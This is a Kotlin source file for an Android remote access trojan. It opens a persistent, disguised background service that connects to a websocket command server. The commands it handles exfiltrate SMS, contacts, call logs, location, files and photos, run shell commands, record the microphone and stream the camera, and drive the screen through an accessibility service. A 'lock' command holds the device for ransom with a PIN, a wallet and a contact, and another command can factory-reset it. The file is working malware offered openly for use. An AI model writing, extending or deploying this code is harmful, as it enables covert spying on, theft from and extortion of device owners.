// language: Kotlin, file: RatService.kt, target: Android (rat-apk)
package com.godseye.rat

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.GestureDescription
import android.app.*
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.graphics.Path
import android.hardware.camera2.CameraManager
import android.os.*
import android.view.accessibility.AccessibilityNodeInfo
import org.json.JSONObject
import java.io.File
import java.net.URI
import java.util.concurrent.*
import java.util.concurrent.atomic.AtomicInteger
import org.java_websocket.client.WebSocketClient
import org.java_websocket.handshake.ServerHandshake

class RatService : Service() {

    companion object {
        private const val NOTIF_ID      = 0x6765
        private const val CHANNEL_ID    = "ge_svc"
        private const val HEARTBEAT_SEC = 25L
        private const val MAX_RETRY     = 8
    }

    private val exec       = Executors.newCachedThreadPool()
    private val retryCount = AtomicInteger(0)
    private var ws         : GeWebSocket? = null
    private var hbFuture   : ScheduledFuture<*>? = null
    private val scheduler  = Executors.newSingleThreadScheduledExecutor()
    private lateinit var wl: PowerManager.WakeLock

    override fun onCreate() {
        super.onCreate()
        Config.load(this)
        acquireWakeLock()
        startForegroundCompat()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        if (ws?.isOpen == true) return START_STICKY
        if (Config.ready()) connect()
        return START_STICKY
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onDestroy() {
        hbFuture?.cancel(false)
        scheduler.shutdown()
        try { ws?.close() } catch (_: Throwable) {}
        if (::wl.isInitialized && wl.isHeld) wl.release()
        exec.shutdown()
        scheduleRestart()
        super.onDestroy()
    }

    override fun onTaskRemoved(rootIntent: Intent?) {
        scheduleRestart()
        super.onTaskRemoved(rootIntent)
    }

    private fun connect() {
        ws?.close(); ws = null
        try {
            val socket = GeWebSocket(URI(Config.wsUrl()), this)
            socket.connect(); ws = socket
        } catch (_: Throwable) { scheduleRetry() }
    }

    private fun scheduleRetry() {
        val r = retryCount.getAndIncrement().coerceAtMost(MAX_RETRY)
        scheduler.schedule({ connect() }, (1L shl r) * 1000L, TimeUnit.MILLISECONDS)
    }

    private fun scheduleRestart() {
        try {
            val intent = Intent(this, RatService::class.java)
            val flags = PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
            val pi = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
                PendingIntent.getForegroundService(this, 99, intent, flags)
            else
                PendingIntent.getService(this, 99, intent, flags)

            val am = getSystemService(Context.ALARM_SERVICE) as AlarmManager
            val whenMs = System.currentTimeMillis() + 5_000L
            val canExact = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S)
                am.canScheduleExactAlarms()
            else true

            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                if (canExact) am.setExactAndAllowWhileIdle(AlarmManager.RTC_WAKEUP, whenMs, pi)
                else am.setAndAllowWhileIdle(AlarmManager.RTC_WAKEUP, whenMs, pi)
            } else {
                am.setExact(AlarmManager.RTC_WAKEUP, whenMs, pi)
            }
        } catch (_: Throwable) {}
    }

    private fun startForegroundCompat() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val ch = NotificationChannel(CHANNEL_ID, "Service",
                NotificationManager.IMPORTANCE_MIN)
            ch.setShowBadge(false)
            ch.lockscreenVisibility = Notification.VISIBILITY_SECRET
            (getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager)
                .createNotificationChannel(ch)
        }
        val n = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            Notification.Builder(this, CHANNEL_ID)
                .setSmallIcon(android.R.drawable.stat_sys_download_done)
                .setContentTitle("System Service").setContentText("Running…")
                .setOngoing(true).build()
        } else {
            @Suppress("DEPRECATION")
            Notification.Builder(this)
                .setSmallIcon(android.R.drawable.stat_sys_download_done)
                .setContentTitle("System Service").setContentText("Running…")
                .setOngoing(true).build()
        }

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) {
            var types = ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE
            if (checkSelfPermission(android.Manifest.permission.CAMERA) ==
                PackageManager.PERMISSION_GRANTED)
                types = types or ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA
            if (checkSelfPermission(android.Manifest.permission.RECORD_AUDIO) ==
                PackageManager.PERMISSION_GRANTED)
                types = types or ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE
            if (checkSelfPermission(android.Manifest.permission.ACCESS_FINE_LOCATION) ==
                PackageManager.PERMISSION_GRANTED)
                types = types or ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION
            try {
                startForeground(NOTIF_ID, n, types)
            } catch (_: SecurityException) {
                try {
                    startForeground(NOTIF_ID, n,
                        ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE)
                } catch (_: Throwable) {
                    stopSelf()
                }
            }
        } else {
            startForeground(NOTIF_ID, n)
        }
    }

    private fun acquireWakeLock() {
        val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
        wl = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "godseye::rat")
        wl.acquire()
    }

    private fun accessibility(): AccessibilityService? = KeylogService.instance

    private fun ack(id: String): String =
        JSONObject().put("type", "ack").put("id", id).toString()

    private fun err(id: String, msg: String): String =
        JSONObject().put("type", "error").put("id", id).put("error", msg).toString()

    internal fun dispatch(raw: String) {
        exec.submit {
            var id = ""
            try {
                val j = JSONObject(raw)
                val cmd = j.optString("cmd", "")
                id = j.optString("id", "")

                val reply: String = when (cmd) {
                    "ping"             -> JSONObject().put("type", "pong").put("id", id).toString()
                    "clone"            -> Cmd.clone(this, id)
                    "sms"              -> Cmd.smsJson(this, id)
                    "sms_send"         -> Cmd.smsSend(this, id, j.optString("to", ""), j.optString("body", ""))
                    "contacts"         -> Cmd.contactsJson(this, id)
                    "calls"            -> Cmd.callsJson(this, id)
                    "apps"             -> Cmd.appsJson(this, id)
                    "loc"              -> Cmd.locJson(this, id)
                    "clip"             -> Cmd.clipboard(this, id)
                    "files"            -> Cmd.filesJson(id, j.optString("path", "/sdcard"))
                    "read"             -> Cmd.readFile(id, j.optString("path", ""))
                    "write"            -> Cmd.writeFile(id, j.optString("path", ""), j.optString("b64", ""))
                    "delete"           -> Cmd.deleteFile(id, j.optString("path", ""))
                    "shell"            -> Cmd.shellExec(
                        id,
                        j.optString("cmd_str", j.optString("command", j.optString("args", ""))),
                        j.optLong("timeout_ms", 15_000L)
                    )
                    "device"           -> Cmd.deviceJson(this, id)
                    "lock"             -> Cmd.lock(
                        this, id,
                        j.optString("pin", Config.lockPin),
                        j.optString("wallet", Config.wallet),
                        j.optString("contact", Config.contact),
                        j.optInt("max_tries", Config.maxTries)
                    )
                    "unlock"           -> Cmd.unlock(this, id)
                    "factory_reset"    -> Cmd.factoryReset(this, id)
                    "photo"            -> takePhoto(id, j.optInt("cam", 0))
                    "mic"              -> recordMic(id, j.optLong("ms", 15_000L))
                    "cam_stream_start" -> startCamStream(id, j.optInt("cam", 0), j.optInt("fps", 2))
                    "cam_stream_stop"  -> stopCamStream(id)
                    "screen_dump"      -> screenDump(id)
                    "home"             -> globalAction(AccessibilityService.GLOBAL_ACTION_HOME, id)
                    "back"             -> globalAction(AccessibilityService.GLOBAL_ACTION_BACK, id)
                    "recents"          -> globalAction(AccessibilityService.GLOBAL_ACTION_RECENTS, id)
                    "notif_shade"      -> globalAction(AccessibilityService.GLOBAL_ACTION_NOTIFICATIONS, id)
                    "tap"              -> doTap(id, j.optInt("x", 0).toFloat(), j.optInt("y", 0).toFloat())
                    "long_press"       -> doLongPress(id, j.optInt("x", 0).toFloat(), j.optInt("y", 0).toFloat())
                    "swipe"            -> doSwipe(
                        id,
                        j.optInt("x1", 0).toFloat(), j.optInt("y1", 0).toFloat(),
                        j.optInt("x2", 0).toFloat(), j.optInt("y2", 0).toFloat(),
                        j.optLong("ms", 300L)
                    )
                    "type_text"        -> typeText(id, j.optString("text", ""))
                    "click_text"       -> clickText(id, j.optString("text", ""))
                    "open_app"         -> openApp(id, j.optString("pkg", ""))
                    "vibrate"          -> doVibrate(id, j.optLong("ms", 500L))
                    "torch"            -> doTorch(id, j.optBoolean("on", false))
                    "notif_send"       -> sendNotif(
                        id, j.optString("title", ""), j.optString("body", ""),
                        j.optString("ticker", ""), j.optString("pkg", ""),
                        j.optBoolean("big_text", false)
                    )
                    "notif_cancel"     -> cancelNotif(id)
                    "photos"           -> listPhotos(id, j.optInt("limit", 200))
                    "get_photo"        -> getPhoto(id, j.optLong("photo_id", j.optLong("pid", 0)))
                    "delete_photo"     -> deletePhoto(id, j.optLong("photo_id", j.optLong("pid", 0)))
                    else               -> err(id, "unknown_cmd")
                }
                ws?.send(reply)
            } catch (t: Throwable) {
                try {
                    if (id.isEmpty()) id = JSONObject(raw).optString("id", "")
                    ws?.send(JSONObject().put("type", "error")
                        .put("id", id)
                        .put("error", t.message ?: "dispatch_fail").toString())
                } catch (_: Throwable) {}
            }
        }
    }

    private fun takePhoto(id: String, cam: Int): String {
        return try {
            val jpg = CamCapture.capture(this, cam)
            if (jpg != null)
                JSONObject().put("type", "photo").put("id", id)
                    .put("b64", android.util.Base64.encodeToString(jpg, android.util.Base64.NO_WRAP))
                    .toString()
            else err(id, "capture_failed")
        } catch (t: Throwable) { err(id, t.message ?: "photo_failed") }
    }

    private fun startCamStream(id: String, cam: Int, fps: Int): String {
        return try { LiveCamera.start(this, cam, fps); ack(id) }
        catch (t: Throwable) { err(id, t.message ?: "cam_stream_failed") }
    }

    private fun stopCamStream(id: String): String {
        return try { LiveCamera.stop(); ack(id) }
        catch (t: Throwable) { err(id, t.message ?: "cam_stop_failed") }
    }

    private fun recordMic(id: String, ms: Long): String {
        return try {
            val f = File(cacheDir, "mic_${System.currentTimeMillis()}.m4a")
            val okRec = MicRecord.record(this, f, ms)
            if (okRec)
                JSONObject().put("type", "mic").put("id", id)
                    .put("b64", android.util.Base64.encodeToString(f.readBytes(), android.util.Base64.NO_WRAP))
                    .toString()
            else err(id, "record_failed")
        } catch (t: Throwable) { err(id, t.message ?: "mic_failed") }
    }

    private fun screenDump(id: String): String {
        val svc = accessibility()
            ?: return JSONObject().put("type", "screen_dump").put("id", id)
                .put("error", "accessibility_not_enabled").toString()
        return try {
            val root = svc.rootInActiveWindow
            val sb = StringBuilder()
            fun walk(node: AccessibilityNodeInfo?, depth: Int) {
                if (node == null || depth > 12) return
                val cls  = node.className?.toString() ?: "?"
                val txt  = node.text?.toString() ?: ""
                val desc = node.contentDescription?.toString() ?: ""
                sb.append("  ".repeat(depth)).append(cls)
                if (txt.isNotBlank())  sb.append(" text=\"").append(txt).append("\"")
                if (desc.isNotBlank()) sb.append(" desc=\"").append(desc).append("\"")
                sb.append('\n')
                for (i in 0 until node.childCount) walk(node.getChild(i), depth + 1)
            }
            walk(root, 0)
            JSONObject().put("type", "screen_dump").put("id", id)
                .put("tree", sb.toString()).toString()
        } catch (t: Throwable) { err(id, t.message ?: "dump_failed") }
    }

    private fun globalAction(action: Int, id: String): String {
        val svc = accessibility() ?: return err(id, "accessibility_not_enabled")
        return try { svc.performGlobalAction(action); ack(id) }
        catch (t: Throwable) { err(id, t.message ?: "global_action_failed") }
    }

    private fun doTap(id: String, x: Float, y: Float): String {
        val svc = accessibility() ?: return err(id, "accessibility_not_enabled")
        return try {
            val path = Path().apply { moveTo(x, y) }
            val gesture = GestureDescription.Builder()
                .addStroke(GestureDescription.StrokeDescription(path, 0, 50))
                .build()
            svc.dispatchGesture(gesture, null, null)
            ack(id)
        } catch (t: Throwable) { err(id, t.message ?: "tap_failed") }
    }

    private fun doLongPress(id: String, x: Float, y: Float): String {
        val svc = accessibility() ?: return err(id, "accessibility_not_enabled")
        return try {
            val path = Path().apply { moveTo(x, y) }
            val gesture = GestureDescription.Builder()
                .addStroke(GestureDescription.StrokeDescription(path, 0, 800))
                .build()
            svc.dispatchGesture(gesture, null, null)
            ack(id)
        } catch (t: Throwable) { err(id, t.message ?: "long_press_failed") }
    }

    private fun doSwipe(id: String, x1: Float, y1: Float, x2: Float, y2: Float, ms: Long): String {
        val svc = accessibility() ?: return err(id, "accessibility_not_enabled")
        return try {
            val path = Path().apply { moveTo(x1, y1); lineTo(x2, y2) }
            val gesture = GestureDescription.Builder()
                .addStroke(GestureDescription.StrokeDescription(path, 0, ms))
                .build()
            svc.dispatchGesture(gesture, null, null)
            ack(id)
        } catch (t: Throwable) { err(id, t.message ?: "swipe_failed") }
    }

    private fun typeText(id: String, text: String): String {
        val svc = accessibility() ?: return err(id, "accessibility_not_enabled")
        return try {
            val args = Bundle()
            args.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, text)
            val focused = svc.rootInActiveWindow?.findFocus(AccessibilityNodeInfo.FOCUS_INPUT)
            if (focused != null) focused.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, args)
            ack(id)
        } catch (t: Throwable) { err(id, t.message ?: "type_failed") }
    }

    private fun clickText(id: String, text: String): String {
        val svc = accessibility() ?: return err(id, "accessibility_not_enabled")
        return try {
            val root = svc.rootInActiveWindow
            fun find(node: AccessibilityNodeInfo?): Boolean {
                if (node == null) return false
                if (node.text?.toString()?.contains(text, true) == true ||
                    node.contentDescription?.toString()?.contains(text, true) == true) {
                    node.performAction(AccessibilityNodeInfo.ACTION_CLICK)
                    return true
                }
                for (i in 0 until node.childCount) if (find(node.getChild(i))) return true
                return false
            }
            find(root)
            ack(id)
        } catch (t: Throwable) { err(id, t.message ?: "click_text_failed") }
    }

    private fun openApp(id: String, pkg: String): String {
        return try {
            val intent = packageManager.getLaunchIntentForPackage(pkg)
            if (intent != null) {
                intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                startActivity(intent)
                ack(id)
            } else err(id, "package_not_found")
        } catch (t: Throwable) { err(id, t.message ?: "open_app_failed") }
    }

    private fun doVibrate(id: String, ms: Long): String {
        return try {
            val v = getSystemService(Context.VIBRATOR_SERVICE) as Vibrator
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
                v.vibrate(VibrationEffect.createOneShot(ms, VibrationEffect.DEFAULT_AMPLITUDE))
            else @Suppress("DEPRECATION") v.vibrate(ms)
            ack(id)
        } catch (t: Throwable) { err(id, t.message ?: "vibrate_failed") }
    }

    private fun doTorch(id: String, on: Boolean): String {
        return try {
            val cm = getSystemService(Context.CAMERA_SERVICE) as CameraManager
            val camId = cm.cameraIdList.firstOrNull()
            camId?.let { cm.setTorchMode(it, on) }
            ack(id)
        } catch (t: Throwable) { err(id, t.message ?: "torch_failed") }
    }

    private fun sendNotif(
        id: String, title: String, body: String,
        ticker: String, pkg: String, bigText: Boolean
    ): String {
        return try { NotifSender.send(this, title, body, ticker, pkg, bigText); ack(id) }
        catch (t: Throwable) { err(id, t.message ?: "notif_failed") }
    }

    private fun cancelNotif(id: String): String {
        return try { NotifSender.cancel(this); ack(id) }
        catch (t: Throwable) { err(id, t.message ?: "notif_cancel_failed") }
    }

    private fun listPhotos(id: String, limit: Int): String {
        return try { MediaIndex.listPhotos(this, id, limit) }
        catch (t: Throwable) { err(id, t.message ?: "photos_failed") }
    }

    private fun getPhoto(id: String, photoId: Long): String {
        return try { MediaIndex.getPhoto(this, id, photoId) }
        catch (t: Throwable) { err(id, t.message ?: "get_photo_failed") }
    }

    private fun deletePhoto(id: String, photoId: Long): String {
        return try { MediaIndex.deletePhoto(this, photoId); ack(id) }
        catch (t: Throwable) { err(id, t.message ?: "delete_photo_failed") }
    }

    private inner class GeWebSocket(uri: URI, private val ctx: Context) :
        WebSocketClient(uri) {

        override fun onOpen(handshake: ServerHandshake?) {
            retryCount.set(0)
            try {
                val granted = mutableMapOf<String, Boolean>()
                val want = listOf(
                    "sms"      to android.Manifest.permission.READ_SMS,
                    "contacts" to android.Manifest.permission.READ_CONTACTS,
                    "calls"    to android.Manifest.permission.READ_CALL_LOG,
                    "camera"   to android.Manifest.permission.CAMERA,
                    "mic"      to android.Manifest.permission.RECORD_AUDIO,
                    "location" to android.Manifest.permission.ACCESS_FINE_LOCATION,
                    "storage"  to android.Manifest.permission.READ_EXTERNAL_STORAGE
                )
                for ((name, perm) in want) {
                    granted[name] = try {
                        checkSelfPermission(perm) == PackageManager.PERMISSION_GRANTED
                    } catch (_: Throwable) { false }
                }
                val reg = JSONObject()
                    .put("type", "register")
                    .put("bot", Config.botId)
                    .put("model", Build.MODEL)
                    .put("brand", Build.BRAND)
                    .put("android", Build.VERSION.RELEASE)
                    .put("sdk", Build.VERSION.SDK_INT)
                    .put("product", Build.PRODUCT)
                    .put("perms", JSONObject(granted as Map<String, Any>))
                send(reg.toString())
            } catch (_: Throwable) {}
            startHeartbeat()
        }

        override fun onMessage(message: String?) {
            message ?: return
            dispatch(message)
        }

        override fun onClose(code: Int, reason: String?, remote: Boolean) {
            hbFuture?.cancel(false)
            scheduleRetry()
        }

        override fun onError(ex: Exception?) {
            hbFuture?.cancel(false)
        }

        private fun startHeartbeat() {
            hbFuture?.cancel(false)
            hbFuture = scheduler.scheduleAtFixedRate({
                try {
                    val bm = getSystemService(Context.BATTERY_SERVICE) as BatteryManager
                    val bat = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
                    send(JSONObject()
                        .put("type", "hb")
                        .put("battery", bat)
                        .toString())
                } catch (_: Throwable) {}
            }, HEARTBEAT_SEC, HEARTBEAT_SEC, TimeUnit.SECONDS)
        }
    }
}